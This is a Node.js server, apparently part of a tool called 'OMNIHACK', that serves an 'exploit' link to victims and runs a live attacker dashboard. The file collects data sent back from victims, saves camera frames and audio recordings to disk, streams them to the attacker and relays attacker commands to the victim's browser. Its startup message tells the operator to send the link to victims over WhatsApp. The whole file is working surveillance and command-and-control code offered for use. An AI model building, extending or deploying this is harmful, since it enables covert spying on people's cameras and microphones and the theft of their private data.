const express = require('express');
const http = require('http');
const { Server } = require('socket.io');
const fs = require('fs');
const path = require('path');

const app = express();
const server = http.createServer(app);
const io = new Server(server);

app.use(express.json());
app.use(express.static('public'));

// Data store
const data = {
  victims: {},
  captures: {}
};

// Ensure data dir exists
if (!fs.existsSync('data')) fs.mkdirSync('data');

// Serve exploit page (the link the victim opens)
app.get('/exploit/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'exploit.html'));
});

// Serve dashboard
app.get('/dashboard/:id', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'dashboard.html'));
});

// Save captured data
app.post('/api/save/:id/:type', (req, res) => {
  const { id, type } = req.params;
  const payload = req.body;
  
  if (!data.captures[id]) data.captures[id] = {};
  if (!data.captures[id][type]) data.captures[id][type] = [];
  
  data.captures[id][type].push(payload);
  
  // Save to file
  const filename = `data/${id}_${type}.json`;
  fs.writeFileSync(filename, JSON.stringify(data.captures[id][type], null, 2));
  
  res.json({ ok: true, count: data.captures[id][type].length });
});

// Get captured data
app.get('/api/data/:id/:type', (req, res) => {
  const { id, type } = req.params;
  const file = `data/${id}_${type}.json`;
  if (fs.existsSync(file)) {
    res.json(JSON.parse(fs.readFileSync(file, 'utf8')));
  } else {
    res.json([]);
  }
});

// WebSocket — real-time communication
io.on('connection', (socket) => {
  
  // Victim connects
  socket.on('victim:join', (victimId) => {
    socket.join(`victim_${victimId}`);
    if (!data.victims[victimId]) data.victims[victimId] = { connected: false, status: {} };
    data.victims[victimId].connected = true;
    io.to(`attacker_${victimId}`).emit('victim:connected', { victimId });
    console.log(`[VICTIM] ${victimId} connected`);
  });
  
  // Victim disconnects
  socket.on('victim:leave', (victimId) => {
    if (data.victims[victimId]) data.victims[victimId].connected = false;
    io.to(`attacker_${victimId}`).emit('victim:disconnected', { victimId });
    console.log(`[VICTIM] ${victimId} disconnected`);
  });
  
  // Attacker connects
  socket.on('attacker:join', (victimId) => {
    socket.join(`attacker_${victimId}`);
    io.to(`victim_${victimId}`).emit('attacker:connected', { victimId });
    console.log(`[ATTACKER] watching victim ${victimId}`);
  });
  
  // Real-time data from victim
  socket.on('victim:data', ({ victimId, type, payload, progress }) => {
    // Save to server
    if (!data.captures[victimId]) data.captures[victimId] = {};
    if (!data.captures[victimId][type]) data.captures[victimId][type] = [];
    data.captures[victimId][type].push(payload);
    
    // Save to file
    const filename = `data/${victimId}_${type}.json`;
    fs.writeFileSync(filename, JSON.stringify(data.captures[victimId][type], null, 2));
    
    // Update status
    if (!data.victims[victimId]) data.victims[victimId] = { connected: true, status: {} };
    data.victims[victimId].status = progress;
    
    // Forward to attacker in real-time
    io.to(`attacker_${victimId}`).emit('victim:data', {
      victimId, type, payload, progress
    });
    
    // Save camera frame to disk
    if (type === 'camera' && payload.dataUrl) {
      const frameFile = `data/${victimId}_camera_${Date.now()}.png`;
      const base64 = payload.dataUrl.split(',')[1];
      fs.writeFileSync(frameFile, Buffer.from(base64, 'base64'));
    }
    
    // Save audio to disk
    if (type === 'audio' && payload.dataUrl) {
      const audioFile = `data/${victimId}_audio_${Date.now()}.webm`;
      const base64 = payload.dataUrl.split(',')[1];
      fs.writeFileSync(audioFile, Buffer.from(base64, 'base64'));
    }
  });
  
  // Attacker requests specific data
  socket.on('attacker:request', ({ victimId, type }) => {
    const file = `data/${victimId}_${type}.json`;
    if (fs.existsSync(file)) {
      const content = JSON.parse(fs.readFileSync(file, 'utf8'));
      socket.emit('attacker:data', { victimId, type, content });
    } else {
      socket.emit('attacker:data', { victimId, type, content: [] });
    }
  });
  
  // Attacker sends command to victim
  socket.on('attacker:command', ({ victimId, command }) => {
    io.to(`victim_${victimId}`).emit('attacker:command', { command });
  });
});

const PORT = 3000;
server.listen(PORT, '0.0.0.0', () => {
  console.log(`\n⚡ THE OMNIHACK SERVER RUNNING`);
  console.log(`   Exploit link:  http://localhost:${PORT}/exploit/VICTIM_ID`);
  console.log(`   Dashboard:     http://localhost:${PORT}/dashboard/VICTIM_ID`);
  console.log(`\n   Send the exploit link to the victim via WhatsApp.`);
  console.log(`   The link auto-executes — zero click needed.\n`);
});